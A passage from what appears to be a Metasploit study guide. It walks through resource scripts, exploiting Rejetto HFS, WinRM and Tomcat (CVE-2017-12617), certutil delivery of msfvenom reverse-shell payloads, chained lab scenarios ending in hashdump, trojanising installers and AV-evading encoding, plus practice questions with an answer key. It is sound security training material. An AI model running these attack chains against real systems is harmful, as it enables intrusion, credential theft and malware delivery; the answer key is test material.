uses are setting up multi handlers and loading and executing payloads.

Analogy: a recipe card. You do not memorise the steps. You read them off
the card in order.

**How it works:**

1. You write the commands in a file with a `.rc` extension.
2. One command per line, in the order you want them.
3. Blank lines are ignored.
4. You run `msfconsole -r file.rc`, or `resource file.rc` inside a console.
5. The console executes each line as if you typed it.
6. The console stays open at the end unless the script ends with `exit`.

**Hands-on: write a handler script and run it.**

The capture shows the file being created with `vim`, then the console
launched with `-r`.

```bash
vim handler.rc
msfconsole -r handler.rc
```

Sample output:

```text
[*] Starting the Metasploit Framework console...
```

The file contents, exactly as captured:

```text
use multi/handler

set PAYLOAD windows/meterpreter/reverse_tcp
set LHOST 10.10.10.5

set LPORT 1234

run
```

How to read it:

- `use multi/handler` loads the listener.
- `set PAYLOAD` and `set LHOST` and `set LPORT` fill the three values that
  must match the generated payload.
- `run` starts the listener.
- The blank lines are harmless. They make the file readable.
- `msfconsole -r handler.rc` runs the whole file at startup, so the handler
  is listening before you do anything else.
- `[*] Starting the Metasploit Framework console...` is the only output
  captured. The handler start line would follow.

**Useful variations:**

- `resource handler.rc` inside a running console.
- `makerc /root/session.rc` saves the commands you typed in this session to
  a file. That is how you turn a working sequence into a script.
- `msfconsole -q -r handler.rc` for a quiet start.
- End the script with `exit` if you want the console to close when it
  finishes.

**Common mistakes and fixes:**

- Putting a `#` comment at the start of a line. Fix: MSF resource files use
  `#` for comments, but a `#` inside a `set` value is literal. Keep comments
  on their own lines.
- Forgetting that the script runs in the current workspace. Fix: add
  `workspace Name` as the first line if the script depends on stored data.
- Running the script twice and getting two handlers on the same port. Fix:
  the second one fails to bind. Check `jobs` and kill the old one.

**Worked example.** You spend ten minutes getting a handler configured
correctly. You run `makerc /root/handler.rc` and the console writes every
command you typed to that file. Next time you run `msfconsole -r
/root/handler.rc` and the handler is up in two seconds. That is the whole
point of the feature.

**Lab question angle:** "How do you run a resource script at startup?"
Answer: `msfconsole -r file.rc`. "What does `makerc` do?" Answer: it saves
the commands from the current session to a resource script.

**Why it works and how defenders stop it:** a script is local and invisible.
What it produces is the same traffic as typing the commands by hand, so the
same detections apply.

**Memory aid:** Write once, run with `-r`, save with `makerc`.

### 3.36 Exploiting HFS

**In one line:** Rejetto HFS 2.3 is a file-sharing web server with a remote
command execution flaw, and MSF has a module for it.

**Theory in simple words.** The course gives five facts:

- An HTTP File Server is a web server designed for file and document
  sharing.
- It typically runs on TCP port 80 and uses HTTP for communication.
- Rejetto HFS is a popular free and open source HTTP file server for Windows
  and Linux.
- Rejetto HFS V2.3 is vulnerable to a remote command execution attack.
- MSF has an exploit module for it.

Analogy: a shop counter that lets customers ask for any item by name. The
flaw is that the clerk also accepts a note that says "open the safe". The
note is the command, and the counter passes it straight through.

**How it works:**

1. You find port 80 open and the version `HttpFileServer httpd 2.3`. The
   `db_nmap` output in block 3.16 shows exactly this.
2. You search MSF for the product.
3. You load the exploit module and set `RHOSTS` and `RPORT`.
4. You choose a payload. A reverse Meterpreter is the usual choice.
5. You run it. The module sends a crafted request that executes a command.
6. The payload calls back and you get a session.

**Hands-on: find and load the module.**

The notes state that a module exists but do not print its path. The path
below is added context; it is the standard module name in MSF.

```text
msf5 > search rejetto
msf5 > use exploit/windows/http/rejetto_hfs_exec
```

How to read it:

- `search rejetto` matches the product name. You should see one exploit
  module.
- `exploit/windows/http/rejetto_hfs_exec` is the module path: Windows
  platform, HTTP category, HFS execution.
- After `use`, the prompt becomes
  `msf5 exploit(windows/http/rejetto_hfs_exec) >`.
- The run output is not captured in the notes, so no sample is reproduced.

**Useful variations:**

- `set RPORT 8080` if HFS is on a non-standard port.
- `set TARGETURI /` if the server is mounted under a path.
- `set payload windows/meterpreter/reverse_tcp` for a staged Meterpreter.
- `check` first, if the module supports it, to confirm the target without
  exploiting.

**Common mistakes and fixes:**

- Assuming any HFS version is vulnerable. Fix: 2.3 is the vulnerable one.
  Check the version in `services` before you fire.
- Using a bind payload when the target is behind NAT. Fix: use a reverse
  payload so the target calls out.
- Forgetting `LHOST`. Fix: the payload has nowhere to call. Set it to your
  reachable address.

**Worked example.** You import a scan and see port 80 with
`HttpFileServer httpd 2.3`. You search `rejetto`, load the module, set
`RHOSTS 10.4.22.173`, `LHOST 10.10.23.4`, and run. The handler catches a
session as the account that runs HFS, which is often an administrator. That
is the whole path from one version string to a shell.

**Lab question angle:** "Which HFS version is vulnerable?" Answer: Rejetto
HFS 2.3. "Which port does HFS use?" Answer: TCP 80 by default.

**Why it works and how defenders stop it:** the server passes user input
into a command without sanitising it. Defenders patch to a fixed version,
run the service as a low-privilege account, and put it behind a reverse
proxy that filters requests.

**Memory aid:** HFS 2.3 on port 80 is a shell waiting for a request.

### 3.37 Exploiting WinRM

**In one line:** WinRM is Windows remote management on ports 5985 and 5986,
and with a valid credential MSF can run commands or get a session.

**Theory in simple words.** The course splits WinRM across two pages.

Page 24 defines it: Windows Remote Management is a Windows remote
management protocol for remote access to Windows systems. It is typically
used to remotely access and interact with Windows hosts on a local network,
to remotely access and execute commands on Windows systems on the internet,
and to manage and configure Windows systems remotely. It uses TCP 5985 and
5986 for HTTPS.

Page 25 adds the attack angle: WinRM implements access control and security
through various forms of authentication. MSF can identify WinRM users and
their passwords and execute commands on the target. MSF also has a WinRM
exploit module that gives a Meterpreter session.

Analogy: a remote control for a Windows machine. You need the remote, which
is the protocol, and the PIN, which is the credential. With both, every
button works.

**How it works:**

1. You find 5985 or 5986 open. That is the signal that WinRM is enabled.
2. You need a credential. WinRM does not have an anonymous mode worth
   trying.
3. You test credentials with an auxiliary login module.
4. With a valid credential you can run commands directly.
5. Or you use the exploit module to get a Meterpreter session.
6. The account's group membership decides what you can do. A local
   administrator gives you full control.

**Hands-on: test credentials, then get a session.**

The notes describe both modules but do not print their paths. The two paths
below are added context.

```text
msf5 > use auxiliary/scanner/winrm/winrm_login
msf5 > use exploit/windows/winrm/winrm_script_exec
```

How to read them:

- `winrm_login` is the auxiliary module. It takes `RHOSTS`, `USER_FILE`,
  `PASS_FILE`, and `RPORT`. It reports valid pairs.
- `winrm_script_exec` is the exploit module. It takes the same credential
  fields plus a payload.
- Both default to port 5985. Set `RPORT 5986` and `SSL true` for the HTTPS
  variant.
- The run output is not captured in the notes, so no sample is reproduced.

**Useful variations:**

- `set RPORT 5986` and `set SSL true` for the TLS port.
- `set DOMAIN WORKGROUP` for a non-domain host.
- `set USERNAME administrator` and `set PASSWORD` once you have a hit.
- `set FORCE_VBS true` if the PowerShell path fails.

**Common mistakes and fixes:**

- Trying WinRM with no credential. Fix: it needs authentication. Get a
  credential from SMB, a hash dump, or a password spray first.
- Using port 5985 with `SSL true`. Fix: 5985 is plain HTTP, 5986 is HTTPS.
  Match the port and the flag.
- Assuming a valid credential means administrator. Fix: check the group.
  A normal user can connect but cannot do much.

**Worked example.** You find 5985 open on a Windows host and you have a
local administrator credential from an SMB attack. You run `winrm_login` to
confirm the pair, then `winrm_script_exec` with a Meterpreter payload. The
session opens as that administrator. WinRM turned a credential into a
shell without touching SMB at all.

**Lab question angle:** "Which ports does WinRM use?" Answer: TCP 5985 for
HTTP and 5986 for HTTPS. "What does WinRM need before you can use it?"
Answer: a valid credential.

**Why it works and how defenders stop it:** WinRM is a legitimate
management channel, so it is often enabled and reachable. Defenders restrict
it to management hosts, require HTTPS, use just-enough administration, and
alert on WinRM connections from unusual sources.

**Memory aid:** 5985 plain, 5986 TLS, credential required.

### 3.38 Exploiting Apache Tomcat

**In one line:** Apache Tomcat 8.5.19 lets an attacker upload a JSP file and
execute it, and MSF has a module that does the upload for you.

**Theory in simple words.** The course spends two pages on Tomcat.

Page 25 defines it: Apache Tomcat, also called the Tomcat server, is a
popular free and open source Java servlet web server. It is used to build
and host dynamic websites and web applications based on the Java platform.
It uses HTTP for communication and runs on TCP 8080 by default.

Page 26 adds the vulnerability: the standard Apache HTTP server hosts
static and dynamic sites, typically in PHP. Tomcat hosts dynamic sites
written in Java. Tomcat V8.5.19 is vulnerable to a remote code execution
flaw that lets an attacker upload and execute a JSP payload. MSF has a
prebuilt module for it.

The two references printed are `CVE-2017-12617` and Apache bugzilla issue
61542.

Analogy: a mail room that accepts any parcel and puts it straight on the
desk. If you can post a parcel, you can put something on the desk.

**How it works:**

1. You find port 8080 open and identify Tomcat.
2. You confirm the version is 8.5.19, or another version affected by
   CVE-2017-12617.
3. You load `exploit/multi/http/tomcat_jsp_upload_bypass`.
4. You set `RHOSTS`, `RPORT 8080`, and `TARGETURI /`.
5. You choose a Java payload. The capture uses a bind shell.
6. You run it. The module uploads a JSP file and requests it, which executes
   the payload.

**Hands-on: read the options and set a bind payload.**

```text
msf5 exploit(multi/http/tomcat_jsp_upload_bypass) > set payload
java/jsp_shell_bind_tcp
payload => java/jsp_shell_bind_tcp
msf5 exploit(multi/http/tomcat_jsp_upload_bypass) > show options
```

Sample output, with the long descriptions shortened:

```text
Module options (exploit/multi/http/tomcat_jsp_upload_bypass):

   Name       Current Setting  Required  Description
   ----       ---------------  --------  -----------
   Proxies                     no        A proxy chain
   RHOSTS     10.2.20.126      yes       The target host or range
   RPORT      8080             yes       The target port (TCP)
   SSL        false            no        Negotiate SSL/TLS
   TARGETURI  /                yes       Path of the Tomcat install
   VHOST                       no        HTTP server virtual host

Payload options (java/jsp_shell_bind_tcp):

   Name   Current Setting  Required  Description
   ----   ---------------  --------  -----------
   LPORT  4444             yes       The listen port
   RHOST  10.2.20.126      no        The target address
   SHELL                   no        The system shell to use.

Exploit target:

   Id  Name
   --  ----
   0   Automatic
```

How to read it:

- `RPORT 8080` is the Tomcat default. If the scan found another port, change
  it.
- `TARGETURI /` is the path of the Tomcat installation. If Tomcat is mounted
  at `/tomcat/`, set that.
- `SSL false` because 8080 is plain HTTP. For 8443, set `SSL true`.
- `java/jsp_shell_bind_tcp` is a bind payload, not a reverse payload. This
  is the important difference. The target opens port 4444 and waits for
  you.
- `RHOST 10.2.20.126` is the target address, which the bind payload needs so
  the module knows where to connect.
- `LPORT 4444` is the port the target listens on. You connect to it after
  the exploit runs.
- `SHELL` is blank, so the payload uses the system default shell.
- `Exploit target: 0 Automatic` means the module picks the right technique
  for the detected version.

**Useful variations:**

- `set payload java/meterpreter/reverse_tcp` for a reverse Meterpreter
  instead of a bind shell. Better when the target can reach you.
- `set LPORT 8081` if 4444 is taken.
- `set TARGETURI /manager/` if the manager application is the target.
- `check` to confirm the version before exploiting.

**Common mistakes and fixes:**

- Using a bind payload when a firewall blocks inbound connections to the
  target. Fix: use a reverse payload.
- Forgetting to connect to the bind port. Fix: after the exploit runs, use
  `connect 10.2.20.126 4444` or let the module do it.
- Assuming every Tomcat is vulnerable. Fix: CVE-2017-12617 affects specific
  versions. Check the version first.

**Worked example.** You find 8080 open and Tomcat 8.5.19. You load the
module, set `RHOSTS 10.2.20.126`, keep `RPORT 8080`, and set the bind
payload. You run it and the module reports the JSP was uploaded and
executed. You then connect to port 4444 and get a shell as the Tomcat
service account.

**Lab question angle:** "Which CVE covers the Tomcat JSP upload flaw?"
Answer: CVE-2017-12617. "Which port does Tomcat use by default?" Answer:
TCP 8080.

**Why it works and how defenders stop it:** the flaw is in how Tomcat
handles a request for a JSP file with a trailing parameter, which lets an
uploaded file be treated as executable. Defenders patch Tomcat, disable
unused connectors, and run the service as a low-privilege account.

**Memory aid:** Tomcat 8080, JSP upload, CVE-2017-12617, bind 4444.

### 3.39 Delivering a Payload with certutil

**In one line:** `certutil -urlcache -f` downloads a file on Windows, and
it is a built-in tool that defenders often allow.

**Theory in simple words.** Once you have a shell on a Windows host, you
need to get your payload onto it. `certutil` is a Windows certificate
utility that can also fetch a URL. Because it is a signed Microsoft binary,
it is less likely to be blocked than a downloaded tool.

The capture on page 27 shows the full chain: build the payload, serve it
over HTTP, then download it on the target with `certutil`.

Analogy: using the building's own courier instead of an outside delivery
van. The courier is already trusted at the door.

**How it works:**

1. You build the payload with msfvenom on your machine.
2. You start an HTTP server in the directory that holds the payload.
3. On the target, you run `certutil -urlcache -f <url> <filename>`.
4. `certutil` downloads the file to the current directory.
5. You run the file.
6. The payload calls back to your handler.

**Hands-on: build, serve, download.**

Build the payload:

```bash
msfvenom -p windows/meterpreter/reverse_tcp LHOST=10.10.5.4 \
  LPORT=1234 -f exe > meterpreter.exe
```

Sample output:

```text
[-] No platform was selected, choosing Msf::Module::Platform::Windows
from the payload
[-] No arch selected, selecting arch: x86 from the payload
No encoder or badchars specified, outputting raw payload
Payload size: 341 bytes
Final size of exe file: 73802 bytes
```

Serve it:

```bash
sudo python -m SimpleHTTPServer 80
```

Sample output:

```text
sudo: setrlimit(RLIMIT_CORE): Operation not permitted
Serving HTTP on 0.0.0.0 port 80 ...
```

Then on the target:

```text
C:\Program Files\Apache Software Foundation\Tomcat 8.5>certutil
-urlcache -f http://10.10.5.4/meterpreter.exe meterpreter.exe
```

Sample output:

```text
CertUtil: -URLCache command completed successfully.
```

How to read it:

- `Payload size: 341 bytes` is the shellcode. `Final size of exe file:
  73802 bytes` is the whole file.
- `Serving HTTP on 0.0.0.0 port 80` means the server listens on every
  interface. `0.0.0.0` is not an address you connect to. You connect to
  `10.10.5.4`.
- `setrlimit(RLIMIT_CORE): Operation not permitted` is a harmless warning
  from `sudo` in that container. The server still started.
- `SimpleHTTPServer` is the Python 2 module name. On Python 3 use
  `python3 -m http.server 80`.
- `-urlcache` tells certutil to use its URL cache. `-f` forces the download
  even if a cached copy exists.
- `CertUtil: -URLCache command completed successfully.` is the only success
  line. If the download failed you would see an error code instead.
- The prompt shows the current directory is the Tomcat installation. That
  tells you the shell came from the Tomcat exploit in block 3.38, and the
  file lands in a directory the service account can write to.

**Useful variations:**

- PowerShell instead:
  `Invoke-WebRequest -Uri http://10.10.5.4/meterpreter.exe -OutFile m.exe`
- `bitsadmin /transfer job /download /priority high <url> <file>` for a
  background download.
- Serve on another port: `python3 -m http.server 8000`.
- Verify the download: `certutil -hashfile meterpreter.exe MD5`.

**Common mistakes and fixes:**

- Using `SimpleHTTPServer` on Python 3. Fix: the module is `http.server`.
  The Python 2 name fails with "No module named SimpleHTTPServer".
- Serving from the wrong directory. Fix: start the server in the directory
  that holds the payload, or the request returns 404.
- Forgetting `-f`. Fix: certutil may use a stale cached copy and you get the
  wrong file.
- Downloading to a directory the account cannot write. Fix: `cd` to
  `C:\Windows\Temp` or the user's home first.

**Worked example.** You have a shell as the Tomcat service account. You
build `meterpreter.exe` with `LHOST=10.10.5.4`, start
`python -m SimpleHTTPServer 80`, and run `certutil -urlcache -f
http://10.10.5.4/meterpreter.exe meterpreter.exe` on the target. It reports
success. You run `meterpreter.exe` and the handler catches a session. The
whole delivery took one command on the target.

**Lab question angle:** "What does `certutil -urlcache -f` do?" Answer: it
downloads a file from a URL and forces the download past the cache. "Why
use certutil instead of a download tool?" Answer: it is a built-in signed
Windows binary, so it is often allowed where other tools are blocked.

**Why it works and how defenders stop it:** the download is a normal HTTP
request from a trusted binary. Defenders block outbound HTTP from servers,
use application control to restrict certutil, and alert on certutil making
network requests, which is a known living-off-the-land pattern.

**Memory aid:** Build, serve, `certutil -urlcache -f`, run.

## 4. Chained Scenarios

Four scenarios, each built only from commands in this module. Read them as
sequences, not as lists.

### Scenario A: From an Nmap XML File to a Session on the HFS Host

You have a scan file and nothing else. The goal is a session on
10.4.22.173.

1. Start the console and confirm the database.

```text
msf6 > db_status
Connected to msf. Connection type: postgresql.
```

2. Create a workspace so this engagement stays separate.

```text
msf6 > workspace -a Lab
[*] Added workspace: Lab
[*] Workspace: Lab
```

3. Import the scan you already have.

```text
msf6 > db_import /root/windows_server_2012
[*] Importing 'Nmap XML' data
[*] Importing host 10.4.22.173
[*] Successfully imported /root/windows_server_2012
```

4. Read the inventory.

```text
msf6 > services
```

Seven ports. Port 80 is `HttpFileServer httpd 2.3`.

5. Find the module.

```text
msf6 > search rejetto
```

6. Load it and set the target.

```text
msf6 > use exploit/windows/http/rejetto_hfs_exec
msf6 exploit(windows/http/rejetto_hfs_exec) > set RHOSTS 10.4.22.173
msf6 exploit(windows/http/rejetto_hfs_exec) > set LHOST 10.10.23.4
msf6 exploit(windows/http/rejetto_hfs_exec) > set LPORT 4444
```

7. Run it. The handler starts, the exploit fires, the session opens.

8. Confirm and stabilise.

```text
meterpreter > sysinfo
meterpreter > getuid
meterpreter > run post/windows/manage/migrate
```

The decision point is step 4. You did not scan again, and you did not guess.
The version string in the database chose the module.

### Scenario B: The Pivot from the First Target to the Second Subnet

You have a shell as `www-data` on 192.86.140.3. The goal is to reach
192.113.124.0/24.

1. Look at the interfaces.

```text
www-data@victim-1:/app/files$ ifconfig
```

Two interfaces: eth0 on 192.86.140.3 and eth1 on 192.113.124.2.

2. Add the route.

```text
meterpreter > run autoroute -s 192.113.124.2
[+] Added route to 192.113.124.2/255.255.255.0 via 192.86.140.3
```

3. Load the port scanner and point it at the new subnet.

```text
msf5 > use auxiliary/scanner/portscan/tcp
msf5 auxiliary(scanner/portscan/tcp) > set RHOSTS 192.113.124.3
msf5 auxiliary(scanner/portscan/tcp) > run
```

4. Read the result: 22, 21, and 80 open.

5. Reach a service directly with `connect`.

```text
msf5 > connect 192.113.124.3 80
```

The decision point is step 1. Without the second interface you have no
route to add. Always run `ifconfig` or `ip a` in a new session before you
plan a pivot.

### Scenario C: The Client-Side Chain from msfvenom to hashdump

You need a session on a Windows 7 workstation and there is no exploitable
service. The goal is a session and local hashes.

1. Build the payload.

```bash
msfvenom -p windows/meterpreter/reverse_tcp LHOST=10.10.10.5 \
  LPORT=1234 -f exe > payloadx86.exe
```

2. Start the handler with the same three values.

```text
msf6 > use multi/handler
msf6 exploit(multi/handler) > set payload windows/meterpreter/reverse_tcp
msf6 exploit(multi/handler) > set LHOST 10.10.10.5
msf6 exploit(multi/handler) > set LPORT 1234
msf6 exploit(multi/handler) > run
```

3. Deliver the file. The user runs it.

4. Catch the session and read the target.

```text
[*] Sending stage (175174 bytes) to 10.10.10.7
[*] Meterpreter session 1 opened (10.10.10.5:1234 -> 10.10.10.7:49225)
meterpreter > sysinfo
```

5. Migrate out of the payload process.

```text
meterpreter > run post/windows/manage/migrate
[+] Successfully migrated into process 1720
```

6. Elevate and dump.

```text
meterpreter > getsystem
meterpreter > hashdump
```

The decision point is step 2. If the payload name, `LHOST`, or `LPORT`
differs by one character, step 4 never happens.

### Scenario D: The Tomcat Chain from JSP Upload to Meterpreter

You have port 8080 open with Tomcat 8.5.19. The goal is a Meterpreter
session.

1. Load the module and set a bind payload.

```text
msf5 > use exploit/multi/http/tomcat_jsp_upload_bypass
msf5 exploit(multi/http/tomcat_jsp_upload_bypass) > set payload
java/jsp_shell_bind_tcp
msf5 exploit(multi/http/tomcat_jsp_upload_bypass) > set RHOSTS 10.2.20.126
msf5 exploit(multi/http/tomcat_jsp_upload_bypass) > run
```

2. The module uploads the JSP and executes it. The target listens on 4444.

3. Connect to the bind port.

```text
msf5 > connect 10.2.20.126 4444
```

4. You now have a shell in the Tomcat directory. Build a Meterpreter
   payload and serve it.

```bash
msfvenom -p windows/meterpreter/reverse_tcp LHOST=10.10.5.4 \
  LPORT=1234 -f exe > meterpreter.exe
sudo python -m SimpleHTTPServer 80
```

5. Download it on the target.

```text
C:\Program Files\Apache Software Foundation\Tomcat 8.5>certutil
-urlcache -f http://10.10.5.4/meterpreter.exe meterpreter.exe
CertUtil: -URLCache command completed successfully.
```

6. Run it. The handler catches a Meterpreter session.

The decision point is step 1. A bind payload is the right choice when the
target cannot reach you but you can reach the target. Every other block in
this module uses a reverse payload, so this is the one place to slow down.

## 5. Decision Guide and Exam Strategy

### If I see X, I try Y

| Signal | First move | Why |
|---|---|---|
| Port 80, HFS 2.3 | `search rejetto`, run it | Version is the flaw |
| Port 8080, Tomcat | JSP upload module | CVE-2017-12617 |
| Port 5985 or 5986 | `winrm_login` | WinRM needs auth |
| Port 3306, MySQL | `mysql_login`, `mysql_enum` | Credentials first |
| Port 25, SMTP | `smtp_version`, `smtp_enum` | Version and users |
| Port 139 or 445 | `smb_enumshares` | Shares and files |
| Port 80, Apache, `/~name` | `apache_userdir_enum` | Username oracle |
| A login form | `http_login`, `AUTH_URI` | Brute force |
| A second interface | `autoroute`, port scan | Pivot |
| A host you cannot route to | `connect` or SOCKS | MSF routing |
| A file to deliver | `msfvenom`, `multi/handler` | Build and catch |
| Payload caught by AV | `-i` or `-x` | Change the signature |
| A session that dies | `migrate` | Process lifetime |
| A credential found | `creds`, reuse it | Password reuse |

### Enumeration checklist for this module

1. `db_status` shows a PostgreSQL connection.
2. `workspace` shows the right workspace with a star.
3. `hosts` and `services` are populated for every target.
4. Every open port has a version in the `info` column.
5. `vulns` lists what the scanners found.
6. `analyze` lists the exploit modules that match.
7. `creds` lists every credential found so far.
8. `loot` lists every file a module wrote.
9. Every session has been through `sysinfo` and `getuid`.
10. Every session has been migrated to a stable process.
11. Every pivot has a route and a successful scan on the far side.
12. Every finding is written down with the host, port, and evidence.

### Common traps

1. Running `hosts` before `db_status`. An empty table can mean no
   connection or no data, and you will guess wrong.
2. Importing into the wrong workspace. The star is the only indicator.
3. Using `db_nmap` with `-oX`. The module already handles the XML.
4. Forgetting `-Pn` on a host behind a firewall. The scan reports the host
   down when it is up.
5. Reading `active (exited)` for PostgreSQL as a failure. It is normal.
6. Using an exploit module when an auxiliary module answers the question.
7. Firing `db_autopwn` with no filter. Use `analyze` first.
8. Mismatching the payload name between msfvenom and the handler.
9. Setting `LHOST` to `127.0.0.1` or to an address the target cannot reach.
10. Using a bind payload when the target cannot accept inbound connections,
    or a reverse payload when it cannot make outbound ones.

### Note-taking in the lab

| Field | Example | Why it matters |
|---|---|---|
| Host | 10.4.22.173 | Every answer names a host |
| Port and service | 80, HttpFileServer 2.3 | The version picks the module |
| Module used | rejetto_hfs_exec | Reproducible evidence |
| Result | Session 1, user `admin` | Proves the exploit worked |

Write the module path, not just the tool name. "Used Metasploit" is not
evidence. "Used `exploit/windows/http/rejetto_hfs_exec` against
10.4.22.173:80" is.

### Turning findings into answers

- A question asks for a version: read the `info` column in `services`.
- A question asks for a username: read `creds`, or the `Users found` line
  from `apache_userdir_enum`.
- A question asks for a hostname: read `sysinfo` or the NetBIOS name from
  `smb_enumshares`.
- A question asks for a file: read `loot` and then the file path.
- A question asks for a flag: read the file, do not guess the format.
- A question asks which module: give the full path, not the short name.

## 6. Practice

### Lab tasks

Eighteen tasks. Each one is a single outcome you can prove. Do them in
order, because later tasks assume the database and workspace from earlier
ones.

**Task 1: Get the database and the console running.**

Goal: `db_status` reports a PostgreSQL connection.

Do:

```bash
sudo systemctl enable postgresql
sudo systemctl start postgresql
sudo systemctl status postgresql
msfconsole
```

Then in the console:

```text
db_status
```

Expect: `Connected to msf. Connection type: postgresql.`

If it fails: check that `systemctl status` shows `active (exited)` with
`status=0/SUCCESS`, then run `sudo msfdb init`.

**Task 2: Create a workspace and prove the data is separate.**

Goal: two workspaces, different contents.

Do: `workspace -a Alpha`, then `hosts`. Then `workspace -a Beta`, then
`hosts`. Then `workspace Alpha` and `hosts` again.

Expect: the first `hosts` in Beta is empty, and switching back to Alpha
shows whatever was there. The `*` follows the current workspace.

**Task 3: Import an Nmap XML file.**

Goal: `services` shows the ports from a file you did not scan in MSF.

Do:

```bash
nmap -Pn -sV -O <target> -oX /root/scan1
```

Then `db_import /root/scan1`.

Expect: `Successfully imported /root/scan1`, then one row per open port in
`services`.

**Task 4: Run db_nmap and compare.**

Goal: the same result with no file.

Do: `db_nmap -Pn -sV <target>`.

Expect: every line prefixed with `[*] Nmap:`, and the same ports in
`services` afterwards. Note the difference: no `-oX`, no import step.

**Task 5: Use search filters.**

Goal: three searches that each return fewer results than the last.

Do: `search smb`, then `search type:auxiliary smb`, then
`search type:auxiliary smb platform:windows`.

Expect: the first is broad, the second is narrower, the third is narrowest.
Write down the count for each.

**Task 6: Grab a banner with connect.**

Goal: a service banner without netcat.

Do: `connect <target> 80`, then type `GET / HTTP/1.0` and press Enter
twice.

Expect: an HTTP response with headers. If you see `Via:`, a proxy is in the
path.

**Task 7: Enumerate SMB shares with file listing.**

Goal: share names and the files inside them.

Do:

```text
use auxiliary/scanner/smb/smb_enumshares
set RHOSTS <target>
set ShowFiles true
run
```

Expect: one `[+]` line per share, with `(DS)` for disk shares and `(I)` for
`IPC$`. With `ShowFiles true`, file names appear under each share.

**Task 8: Read HTTP headers.**

Goal: the server version.

Do: `use auxiliary/scanner/http/http_header`, set `RHOSTS`, run.

Expect: a `SERVER:` line with a product and version. Write the version
down. It is the input to the next decision.

**Task 9: Brute force an HTTP login.**

Goal: one working credential.

Do: find the protected path with `dir_scanner`, then:

```text
use auxiliary/scanner/http/http_login
set RHOSTS <target>
set AUTH_URI /secure/
set STOP_ON_SUCCESS true
set VERBOSE false
run
```

Expect: one `[+]` line with a username and password. If nothing is found,
try `set USER_AS_PASS true`.

**Task 10: Enumerate Apache UserDir.**

Goal: at least one valid username.

Do:

```text
use auxiliary/scanner/http/apache_userdir_enum
set RHOSTS <target>
set USER_FILE /usr/share/metasploit-framework/data/wordlists/
common_users.txt
run
```

Expect: a `Users found:` summary line. A 403 counts as a hit.

**Task 11: Brute force MySQL and enumerate it.**

Goal: a credential and the account list.

Do: `mysql_login` with `USERNAME root` and a `PASS_FILE`, then `mysql_enum`
with the pair you found.

Expect: `creds` shows the accounts, including any blank password and the
hashes.

**Task 12: Dump the schema and read the loot.**

Goal: the table structure in a file.

Do: `mysql_schemadump` with valid credentials, then `loot`, then read the
file path it prints.

Expect: a text file with `CREATE TABLE` statements. Note the timestamp in
the filename.

**Task 13: Pivot and scan the second subnet.**

Goal: open ports on a host you cannot route to.

Do: get a session, run `ifconfig`, note the second interface, run
`run autoroute -s <second-interface-address>`, then
`use auxiliary/scanner/portscan/tcp` with `RHOSTS` set to a host in that
subnet.

Expect: `Added route ... via <first-interface-address>`, then `[+]` lines
for open ports.

**Task 14: Build a payload and catch it.**

Goal: a Meterpreter session from a file you built.

Do: `msfvenom -p windows/meterpreter/reverse_tcp LHOST=<you>` with
`LPORT=1234 -f exe > p.exe`, then `multi/handler` with the same three
values, then run `p.exe` on the target.

Expect: `Sending stage` and `Meterpreter session 1 opened`.

**Task 15: Encode and compare.**

Goal: three payload sizes for the same payload.

Do: build it three times, once plain, once with `-e x86/shikata_ga_nai`,
once with `-i 10`.

Expect: payload sizes of 354, 381, and 624 bytes. The exe file size stays
73802 bytes each time.

**Task 16: Trojanise an installer.**

Goal: a payload inside a real program.

Do: add `-x <installer>.exe -k` to the msfvenom command.

Expect: a file roughly the size of the installer plus the payload. Run it
and confirm the installer opens and the handler catches a session.

**Task 17: Write a resource script.**

Goal: a handler that starts from one command.

Do: write `handler.rc` with `use multi/handler`, the three `set` lines, and
`run`. Then `msfconsole -r handler.rc`.

Expect: the handler starts without you typing anything.

**Task 18: Exploit Tomcat and deliver with certutil.**

Goal: a Meterpreter session that started as a JSP upload.

Do: `tomcat_jsp_upload_bypass` with `java/jsp_shell_bind_tcp`, connect to
the bind port, then `certutil -urlcache -f` to download a Meterpreter exe,
then run it.

Expect: `CertUtil: -URLCache command completed successfully.` and a
Meterpreter session.

### Exam-style questions

These ten questions are written for this guide. They are not real exam
questions and no claim is made that they are.

**Q1.** Which module type performs port scanning and enumeration?

- A. Exploit
- B. Payload
- C. Auxiliary
- D. Encoder

**Q2.** What does `db_status` confirm?

- A. That the target database is reachable
- B. That msfconsole is connected to PostgreSQL
- C. That the workspace is empty
- D. That nmap is installed

**Q3.** Which nmap flag produces a file that `db_import` can read?

- A. `-oN`
- B. `-oG`
- C. `-oX`
- D. `-oS`

**Q4.** What is a stager?

- A. The full payload downloaded after exploitation
- B. A small payload that opens a channel and downloads the stage
- C. An encoder for Windows payloads
- D. A module that scans ports

**Q5.** Which payload is staged?

- A. `windows/meterpreter_reverse_tcp`
- B. `windows/shell_reverse_tcp`
- C. `windows/meterpreter/reverse_tcp`
- D. `windows/x64/shell_reverse_tcp`

**Q6.** Which port does WinRM use for HTTPS?

- A. 5985
- B. 5986
- C. 8080
- D. 8443

**Q7.** Which CVE covers the Apache Tomcat JSP upload flaw in this module?

- A. CVE-2017-0144
- B. CVE-2017-12617
- C. CVE-2019-0708
- D. CVE-2021-44228

**Q8.** What does `-i 10` do in a msfvenom command?

- A. Sets the payload to 10 bytes
- B. Runs the encoder ten times
- C. Sets the iteration timeout to 10 seconds
- D. Builds ten payload files

**Q9.** Which command adds a route to a subnet through an existing session?

- A. `route add`
- B. `autoroute`
- C. `db_nmap`
- D. `connect`

**Q10.** What does `ShowFiles true` do in `smb_enumshares`?

- A. Shows hidden shares only
- B. Lists files inside each share
- C. Shows the file permissions
- D. Downloads every file

### Answer key

**Q1: C.** Auxiliary modules scan, enumerate, and fuzz. They do not
exploit. See block 3.4.

**Q2: B.** `db_status` reports whether this console is connected to the
database. It says nothing about the target. See block 3.10.

**Q3: C.** `-oX` writes XML. `-oN` is normal text and cannot be imported.
See block 3.14.

**Q4: B.** The stager opens the channel and downloads the stage. See block
3.5.

**Q5: C.** The slash after `meterpreter` marks the staged variant. The
underscore form is non-staged. See block 3.5.

**Q6: B.** 5985 is HTTP, 5986 is HTTPS. See block 3.37.

**Q7: B.** CVE-2017-12617. CVE-2017-0144 is EternalBlue. See block 3.38.

**Q8: B.** `-i` sets the number of encoding iterations. See block 3.32.

**Q9: B.** `autoroute` adds the route. `route add` is not the MSF command.
See block 3.18.

**Q10: B.** `ShowFiles true` lists the files inside each share. See block
3.19.

## 7. Recap Card and Flashcards

### Recap Card

One line per command, with the block where it is explained.

```text
msfconsole                                    start the console      3.1
msfconsole -q -x "use ...; run; exit"         scripted one-liner     3.2
use <module path>                             load a module          3.3
info                                          read module metadata   3.4
